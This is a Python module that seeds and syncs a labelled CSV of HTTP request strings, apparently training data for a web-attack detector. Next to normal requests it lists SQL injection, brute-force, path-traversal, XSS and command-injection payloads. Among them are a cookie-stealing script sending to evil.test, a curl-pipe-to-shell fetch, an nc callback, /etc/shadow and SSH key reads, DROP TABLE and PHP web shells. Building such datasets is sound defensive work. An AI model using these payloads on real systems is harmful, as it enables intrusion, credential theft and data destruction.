import csv
from pathlib import Path
from typing import List, Tuple

DATASET_PATH = Path(__file__).resolve().parents[2] / "data" / "attack_dataset.csv"

SEED_SAMPLES: List[Tuple[str, str]] = [
    # NORMAL
    ("GET / HTTP/1.1", "NORMAL"),
    ("GET /index.html HTTP/1.1", "NORMAL"),
    ("GET /api/products?category=books HTTP/1.1", "NORMAL"),
    ("GET /search?q=laptop HTTP/1.1", "NORMAL"),
    ("GET /search?q=cybersecurity+notes HTTP/1.1", "NORMAL"),
    ("GET /search?q=python+fastapi HTTP/1.1", "NORMAL"),
    ("GET /about HTTP/1.1", "NORMAL"),
    ("GET /contact HTTP/1.1", "NORMAL"),
    ("GET /files?name=readme.txt HTTP/1.1", "NORMAL"),
    ("GET /files?name=report.pdf HTTP/1.1", "NORMAL"),
    ("POST /login user=alice&pass=welcome2026", "NORMAL"),
    ("POST /login user=bob&pass=mysecret123", "NORMAL"),
    ("GET /api/status HTTP/1.1", "NORMAL"),
    ("GET /assets/logo.png HTTP/1.1", "NORMAL"),
    ("GET /docs HTTP/1.1", "NORMAL"),
    ("GET /search?q=ubuntu+server HTTP/1.1", "NORMAL"),
    ("GET /search?q=network+monitor HTTP/1.1", "NORMAL"),
    ("GET /profile?id=42 HTTP/1.1", "NORMAL"),
    ("GET /dashboard HTTP/1.1", "NORMAL"),
    ("POST /feedback msg=great+service", "NORMAL"),
    ("GET /products HTTP/1.1", "NORMAL"),
    ("GET /products?category=electronics HTTP/1.1", "NORMAL"),
    ("GET /search?q=keyboard HTTP/1.1", "NORMAL"),
    ("GET /search?q=monitor+stand HTTP/1.1", "NORMAL"),
    ("GET /search?q=wireless+mouse HTTP/1.1", "NORMAL"),
    ("GET /cart HTTP/1.1", "NORMAL"),
    ("POST /cart/add item_id=12&qty=1", "NORMAL"),
    ("GET /checkout HTTP/1.1", "NORMAL"),
    ("GET /orders/1042 HTTP/1.1", "NORMAL"),
    ("GET /help HTTP/1.1", "NORMAL"),
    ("GET /faq HTTP/1.1", "NORMAL"),
    ("GET /terms HTTP/1.1", "NORMAL"),
    ("GET /privacy HTTP/1.1", "NORMAL"),
    ("GET /static/app.css HTTP/1.1", "NORMAL"),
    ("GET /static/bundle.js HTTP/1.1", "NORMAL"),
    ("GET /images/banner.jpg HTTP/1.1", "NORMAL"),
    ("GET /api/health HTTP/1.1", "NORMAL"),
    ("GET /api/categories HTTP/1.1", "NORMAL"),
    ("GET /search?q=usb+hub HTTP/1.1", "NORMAL"),
    ("GET /search?q=hoodie HTTP/1.1", "NORMAL"),
    ("GET /search?q=denim+jacket HTTP/1.1", "NORMAL"),
    ("GET /search?q=knit+sweater HTTP/1.1", "NORMAL"),
    ("GET /uploads HTTP/1.1", "NORMAL"),
    ("POST /upload filename=invoice.pdf content_type=application/pdf", "NORMAL"),
    ("POST /upload filename=receipt_2026.pdf content_type=application/pdf", "NORMAL"),
    ("POST /upload filename=lookbook.png content_type=image/png", "NORMAL"),
    ("POST /upload filename=product_photo.jpg content_type=image/jpeg", "NORMAL"),
    ("POST /upload filename=notes.txt content_type=text/plain", "NORMAL"),
    ("POST /login user=john&pass=spring2026", "NORMAL"),
    # SQL_INJECTION
    ("GET /search?q=' OR '1'='1 HTTP/1.1", "SQL_INJECTION"),
    ("GET /search?q=' OR 1=1-- HTTP/1.1", "SQL_INJECTION"),
    ("GET /search?q=admin'-- HTTP/1.1", "SQL_INJECTION"),
    ("GET /search?q=1 UNION SELECT username,password FROM users-- HTTP/1.1", "SQL_INJECTION"),
    ("GET /search?q=' UNION SELECT NULL,table_name FROM information_schema.tables-- HTTP/1.1", "SQL_INJECTION"),
    ("POST /login user=admin' OR '1'='1'--&pass=x", "SQL_INJECTION"),
    ("POST /login user=' OR 1=1#&pass=123", "SQL_INJECTION"),
    ("GET /api/users?id=1 OR 1=1 HTTP/1.1", "SQL_INJECTION"),
    ("GET /search?q='; DROP TABLE users;-- HTTP/1.1", "SQL_INJECTION"),
    ("GET /search?q=1' AND SLEEP(5)-- HTTP/1.1", "SQL_INJECTION"),
    ("GET /profile?id=1 UNION ALL SELECT 1,2,3-- HTTP/1.1", "SQL_INJECTION"),
    ("GET /search?q=test' WAITFOR DELAY '0:0:5'-- HTTP/1.1", "SQL_INJECTION"),
    ("POST /login user=admin' UNION SELECT 1,'hash'--&pass=a", "SQL_INJECTION"),
    ("GET /search?q=' OR 'x'='x HTTP/1.1", "SQL_INJECTION"),
    ("GET /api/users?id=-1 UNION SELECT 1,password,email FROM users HTTP/1.1", "SQL_INJECTION"),
    ("GET /search?q=1' ORDER BY 10-- HTTP/1.1", "SQL_INJECTION"),
    ("GET /search?q=' AND 1=CONVERT(int,@@version)-- HTTP/1.1", "SQL_INJECTION"),
    ("GET /search?q=admin' OR 1=1 LIMIT 1-- HTTP/1.1", "SQL_INJECTION"),
    ("GET /search?q=') OR ('1'='1 HTTP/1.1", "SQL_INJECTION"),
    ("POST /login user=test' OR ''='&pass=' OR ''='", "SQL_INJECTION"),
    ("GET /search?q=1' OR '1'='1' /* HTTP/1.1", "SQL_INJECTION"),
    ("GET /search?q=' OR 1=1-- - HTTP/1.1", "SQL_INJECTION"),
    ("GET /products?id=1 AND 1=1 HTTP/1.1", "SQL_INJECTION"),
    ("GET /products?id=1 AND 1=2 UNION SELECT 1,2,3-- HTTP/1.1", "SQL_INJECTION"),
    ("GET /search?q=' UNION SELECT username,password FROM users-- HTTP/1.1", "SQL_INJECTION"),
    ("GET /search?q=x' OR 1=1 OR 'a'='a HTTP/1.1", "SQL_INJECTION"),
    ("POST /login user=admin'--&pass=anything", "SQL_INJECTION"),
    ("GET /search?q='; EXEC xp_cmdshell('whoami');-- HTTP/1.1", "SQL_INJECTION"),
    ("GET /search?q=1' HAVING 1=1-- HTTP/1.1", "SQL_INJECTION"),
    ("GET /search?q=' OR EXISTS(SELECT * FROM users)-- HTTP/1.1", "SQL_INJECTION"),
    # BRUTE_FORCE
    ("POST /login user=admin&pass=123456 [burst_attempt=6]", "BRUTE_FORCE"),
    ("POST /login user=admin&pass=password [burst_attempt=7]", "BRUTE_FORCE"),
    ("POST /login user=admin&pass=admin123 [burst_attempt=8]", "BRUTE_FORCE"),
    ("POST /login user=root&pass=toor [burst_attempt=9]", "BRUTE_FORCE"),
    ("POST /login user=admin&pass=qwerty [burst_attempt=10]", "BRUTE_FORCE"),
    ("POST /login user=administrator&pass=letmein [burst_attempt=12]", "BRUTE_FORCE"),
    ("POST /login user=tyler&pass=111111 [burst_attempt=6]", "BRUTE_FORCE"),
    ("POST /login user=admin&pass=pass1234 [burst_attempt=15]", "BRUTE_FORCE"),
    ("POST /login user=root&pass=root123 [burst_attempt=11]", "BRUTE_FORCE"),
    ("POST /login user=guest&pass=guest [burst_attempt=8]", "BRUTE_FORCE"),
    ("POST /auth/token user=admin&pass=000000 [burst_attempt=14]", "BRUTE_FORCE"),
    ("POST /login user=admin&pass=dragon [burst_attempt=9]", "BRUTE_FORCE"),
    ("POST /login user=admin&pass=monkey [burst_attempt=7]", "BRUTE_FORCE"),
    ("POST /login user=user&pass=12345678 [burst_attempt=10]", "BRUTE_FORCE"),
    ("POST /login user=admin&pass=iloveyou [burst_attempt=13]", "BRUTE_FORCE"),
    ("POST /login user=sysadmin&pass=changeme [burst_attempt=6]", "BRUTE_FORCE"),
    ("POST /login user=admin&pass=welcome1 [burst_attempt=8]", "BRUTE_FORCE"),
    ("POST /login user=root&pass=alpine [burst_attempt=7]", "BRUTE_FORCE"),
    ("POST /login user=admin&pass=secret [burst_attempt=12]", "BRUTE_FORCE"),
    ("POST /login user=admin&pass=test123 [burst_attempt=9]", "BRUTE_FORCE"),
    ("POST /login user=admin&pass=letmein1 [burst_attempt=11]", "BRUTE_FORCE"),
    ("POST /login user=admin&pass=password123 [burst_attempt=16]", "BRUTE_FORCE"),
    ("POST /login user=root&pass=12345 [burst_attempt=18]", "BRUTE_FORCE"),
    ("POST /login user=admin&pass=qwerty123 [burst_attempt=20]", "BRUTE_FORCE"),
    ("POST /login user=operator&pass=admin [burst_attempt=7]", "BRUTE_FORCE"),
    ("POST /login user=tyler&pass=password [burst_attempt=10]", "BRUTE_FORCE"),
    ("POST /login user=admin&pass=master [burst_attempt=13]", "BRUTE_FORCE"),
    ("POST /login user=admin&pass=shadow [burst_attempt=15]", "BRUTE_FORCE"),
    ("POST /login user=root&pass=toor123 [burst_attempt=17]", "BRUTE_FORCE"),
    ("POST /login user=admin&pass=pass [burst_attempt=19]", "BRUTE_FORCE"),
    # PATH_TRAVERSAL
    ("GET /files?name=../../etc/passwd HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /files?name=../../../etc/shadow HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /files?name=..%2f..%2fetc%2fpasswd HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /files?name=....//....//etc/passwd HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /.env HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /.git/config HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /admin/config.php HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /wp-admin/install.php HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /etc/passwd HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /files?name=../../../../windows/win.ini HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /backup.sql HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /db.sqlite3 HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /files?name=../.env HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /cgi-bin/.%2e/.%2e/etc/passwd HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /server-status HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /phpinfo.php HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /files?name=../../../var/log/auth.log HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /api/../.env HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /../../etc/hosts HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /config.json HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /files?name=../../../../etc/passwd HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /files?name=../../etc/group HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /files?name=..%2f..%2f.env HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /files?name=../../../root/.ssh/id_rsa HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /admin/.env HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /.git/HEAD HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /files?name=..%252f..%252fetc/passwd HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /download?file=../../database.db HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /files?name=../../../proc/self/environ HTTP/1.1", "PATH_TRAVERSAL"),
    ("GET /wp-config.php.bak HTTP/1.1", "PATH_TRAVERSAL"),
    # XSS
    ("GET /search?q=<script>alert(1)</script> HTTP/1.1", "XSS"),
    ("GET /search?q=<script>alert('XSS')</script> HTTP/1.1", "XSS"),
    ("GET /search?q=<img src=x onerror=alert(1)> HTTP/1.1", "XSS"),
    ("GET /search?q=<svg onload=alert(document.domain)> HTTP/1.1", "XSS"),
    ("GET /search?q=\"><script>alert(document.cookie)</script> HTTP/1.1", "XSS"),
    ("GET /search?q=<body onload=alert(1)> HTTP/1.1", "XSS"),
    ("GET /search?q=<iframe src=javascript:alert(1)> HTTP/1.1", "XSS"),
    ("GET /search?q=javascript:alert(1) HTTP/1.1", "XSS"),
    ("GET /profile?name=<a href=\"javascript:alert(1)\">click</a> HTTP/1.1", "XSS"),
    ("POST /feedback msg=<script>fetch('https://evil.test/?c='+document.cookie)</script>", "XSS"),
    ("GET /search?q=<input autofocus onfocus=alert(1)> HTTP/1.1", "XSS"),
    ("GET /search?q=<details open ontoggle=alert(1)> HTTP/1.1", "XSS"),
    ("GET /search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E HTTP/1.1", "XSS"),
    ("GET /search?q=';alert(String.fromCharCode(88,83,83));// HTTP/1.1", "XSS"),
    ("GET /search?q=<svg/onload=prompt(1)> HTTP/1.1", "XSS"),
    ("GET /search?q=<marquee onstart=alert(1)> HTTP/1.1", "XSS"),
    ("POST /comment body=<img src=invalid onerror=console.log(document.cookie)>", "XSS"),
    ("GET /search?q=<object data=\"javascript:alert(1)\"> HTTP/1.1", "XSS"),
    ("GET /search?q=<video><source onerror=alert(1)> HTTP/1.1", "XSS"),
    ("GET /search?q=\" onmouseover=\"alert(1) HTTP/1.1", "XSS"),
    ("GET /search?q=<math><mtext></mtext><script>alert(1)</script></math> HTTP/1.1", "XSS"),
    ("GET /search?q=<script src=//evil.example/x.js></script> HTTP/1.1", "XSS"),
    ("POST /profile bio=<div style=\"width:expression(alert(1))\">", "XSS"),
    ("GET /search?q=<link rel=stylesheet href=javascript:alert(1)> HTTP/1.1", "XSS"),
    ("GET /search?q=<iframe srcdoc=\"<script>alert(1)</script>\"> HTTP/1.1", "XSS"),
    # COMMAND_INJECTION
    ("GET /api/tools?host=test;id HTTP/1.1", "COMMAND_INJECTION"),
    ("GET /api/tools?host=test&&whoami HTTP/1.1", "COMMAND_INJECTION"),
    ("GET /files?name=report.txt|cat /etc/passwd HTTP/1.1", "COMMAND_INJECTION"),
    ("GET /files?name=readme.txt;uname -a HTTP/1.1", "COMMAND_INJECTION"),
    ("GET /api/tools?cmd=$(whoami) HTTP/1.1", "COMMAND_INJECTION"),
    ("GET /api/tools?cmd=`id` HTTP/1.1", "COMMAND_INJECTION"),
    ("GET /ping?host=127.0.0.1;cat /etc/shadow HTTP/1.1", "COMMAND_INJECTION"),
    ("POST /api/tools cmd=127.0.0.1 && ls -la /etc", "COMMAND_INJECTION"),
    ("GET /ping?host=127.0.0.1 || /bin/sh -i HTTP/1.1", "COMMAND_INJECTION"),
    ("GET /api/tools?cmd=test;curl http://10.0.0.1/payload.sh|sh HTTP/1.1", "COMMAND_INJECTION"),
    ("GET /api/tools?cmd=test;wget http://10.0.0.1/test -O /tmp/x HTTP/1.1", "COMMAND_INJECTION"),
    ("POST /upload filename=shell.php content_type=application/x-php <?php system($_GET['c']); ?>", "COMMAND_INJECTION"),
    ("POST /upload filename=probe.php content_type=application/octet-stream <?php passthru('id'); ?>", "COMMAND_INJECTION"),
    ("POST /upload filename=script.sh content_type=text/x-shellscript #!/bin/bash whoami", "COMMAND_INJECTION"),
    ("GET /api/tools?cmd=foo|python3 -c 'import os;os.system(\"id\")' HTTP/1.1", "COMMAND_INJECTION"),
    ("GET /ping?host=127.0.0.1%3Bid HTTP/1.1", "COMMAND_INJECTION"),
    ("GET /ping?host=test%26%26whoami HTTP/1.1", "COMMAND_INJECTION"),
    ("GET /api/tools?cmd=a;powershell -Command Get-Process HTTP/1.1", "COMMAND_INJECTION"),
    ("GET /api/tools?cmd=a&&cmd.exe /c dir HTTP/1.1", "COMMAND_INJECTION"),
    ("POST /feedback msg=$(cat /etc/passwd)", "COMMAND_INJECTION"),
    ("GET /files?name=a.txt|nc 10.0.0.1 4444 HTTP/1.1", "COMMAND_INJECTION"),
    ("GET /search?q=test;echo vulnerable HTTP/1.1", "COMMAND_INJECTION"),
    ("POST /upload filename=backdoor.phtml content_type=text/php <?= shell_exec('uname -a'); ?>", "COMMAND_INJECTION"),
    ("GET /search?q=x`uname -a` HTTP/1.1", "COMMAND_INJECTION"),
    ("GET /search?q=test;bash -c id HTTP/1.1", "COMMAND_INJECTION"),
]


def ensure_dataset() -> Path:
    DATASET_PATH.parent.mkdir(parents=True, exist_ok=True)
    if not DATASET_PATH.exists():
        with DATASET_PATH.open("w", newline="", encoding="utf-8") as f:
            w = csv.writer(f)
            w.writerow(["payload", "label"])
            w.writerows(SEED_SAMPLES)
    return DATASET_PATH


def sync_seed_samples() -> int:
    """Ensure all built-in SEED_SAMPLES exist in attack_dataset.csv without duplicating rows."""
    ensure_dataset()
    existing = set()
    with DATASET_PATH.open("r", encoding="utf-8") as f:
        reader = csv.DictReader(f)
        for row in reader:
            p = (row.get("payload") or "").strip()
            l = (row.get("label") or "").strip().upper()
            if p and l:
                existing.add((p, l))
    added = 0
    with DATASET_PATH.open("a", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        for p, l in SEED_SAMPLES:
            key = (p.strip(), l.strip().upper())
            if key not in existing:
                w.writerow([key[0], key[1]])
                existing.add(key)
                added += 1
    return added


def load_dataset() -> List[Tuple[str, str]]:
    ensure_dataset()
    rows: List[Tuple[str, str]] = []
    with DATASET_PATH.open("r", encoding="utf-8") as f:
        reader = csv.DictReader(f)
        for row in reader:
            p = (row.get("payload") or "").strip()
            l = (row.get("label") or "").strip()
            if p and l:
                rows.append((p, l))
    return rows


def append_sample(payload: str, label: str) -> None:
    ensure_dataset()
    with DATASET_PATH.open("a", newline="", encoding="utf-8") as f:
        csv.writer(f).writerow([payload.strip(), label.strip().upper()])
